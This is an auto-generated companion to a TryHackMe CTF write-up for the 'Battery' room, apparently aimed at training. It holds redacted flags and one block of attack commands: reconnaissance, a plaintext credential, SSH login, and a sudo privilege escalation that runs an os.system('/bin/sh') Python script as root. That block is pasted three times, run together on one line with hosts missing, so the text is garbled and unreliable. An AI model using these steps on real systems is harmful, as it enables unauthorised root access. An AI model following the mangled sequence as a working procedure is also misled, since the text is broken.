# Battery - TryHackMe writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3AB79B8785FB3C69`
> Repository: Esther7171/TryHackMe-Walkthroughs
> Original path: Room/Battery/readme.md
> Source: https://github.com/Esther7171/TryHackMe-Walkthroughs/blob/138c0c2c34de41237df1170ed20b355e15193173/Room/Battery/readme.md
> License: BSD
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Electricity bill portal has been hacked many times in the past , so we have fired one of the employee from the security team , As a new recruit you need to work like a hacker to find the loop holes in the portal and gain root access to the server . Hope you will enjoy the journey !

## Concept

Electricity bill portal has been hacked many times in the past , so we have fired one of the employee from the security team , As a new recruit you need to work like a hacker to find the loop holes in the portal and gain root access to the server . Hope you will enjoy the journey !

## Objective

Reproduce the documented solution for Battery - TryHackMe writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Base Flag :
- User Flag :
- User Flag : (command 2)
- Writeup

## Tools

nmap, gobuster, dirb, python, strings

## Phases

### flag_recovery: Base Flag :

Perform the documented Base Flag : step.

Documented artifact:
<REDACTED_FLAG>

### flag_recovery: User Flag :

Perform the documented User Flag : step.

Documented artifact:
<REDACTED_FLAG>

### flag_recovery: User Flag : (command 2)

Perform the documented User Flag : step.

Documented artifact:
<REDACTED_FLAG>

### analysis: Writeup

nmap -sSCV gobuster dir -u http:// -w /usr/share/dirb/wordlists /common.txt -x txt,php /register.php /report strings report echo "base64EncodedString" | base64 -d >> output.php cyber:super#secure&password! ssh cyber@ cat flag1.txt sudo -l echo 'import os; os.system("/bin/sh")' > /home/cyber/run.py chmod +x run.py cyber@ubuntu:~$ sudo /usr/bin/python3 /home/cyber/run.py cat /root/root.txt cd /home ls cyber yash cd cyber ls cyber yash emergency.py fernet flag2.txt root.txt cat flag2.txt

Documented artifact:
<REDACTED_FLAG>

**Expected:** output.

### analysis: Writeup (command 2)

nmap -sSCV gobuster dir -u http:// -w /usr/share/dirb/wordlists /common.txt -x txt,php /register.php /report strings report echo "base64EncodedString" | base64 -d >> output.php cyber:super#secure&password! ssh cyber@ cat flag1.txt sudo -l echo 'import os; os.system("/bin/sh")' > /home/cyber/run.py chmod +x run.py cyber@ubuntu:~$ sudo /usr/bin/python3 /home/cyber/run.py cat /root/root.txt cd /home ls cyber yash cd cyber ls cyber yash emergency.py fernet flag2.txt root.txt cat flag2.txt

Documented artifact:
<REDACTED_FLAG>

**Expected:** output.

### analysis: Writeup (command 3)

nmap -sSCV gobuster dir -u http:// -w /usr/share/dirb/wordlists /common.txt -x txt,php /register.php /report strings report echo "base64EncodedString" | base64 -d >> output.php cyber:super#secure&password! ssh cyber@ cat flag1.txt sudo -l echo 'import os; os.system("/bin/sh")' > /home/cyber/run.py chmod +x run.py cyber@ubuntu:~$ sudo /usr/bin/python3 /home/cyber/run.py cat /root/root.txt cd /home ls cyber yash cd cyber ls cyber yash emergency.py fernet flag2.txt root.txt cat flag2.txt

Documented artifact:
<REDACTED_FLAG>

**Expected:** output.

## Source

- Repository: `Esther7171/TryHackMe-Walkthroughs`
- Path: `Room/Battery/readme.md`
- Commit: `138c0c2c34de41237df1170ed20b355e15193173`
- URL: https://github.com/Esther7171/TryHackMe-Walkthroughs/blob/138c0c2c34de41237df1170ed20b355e15193173/Room/Battery/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
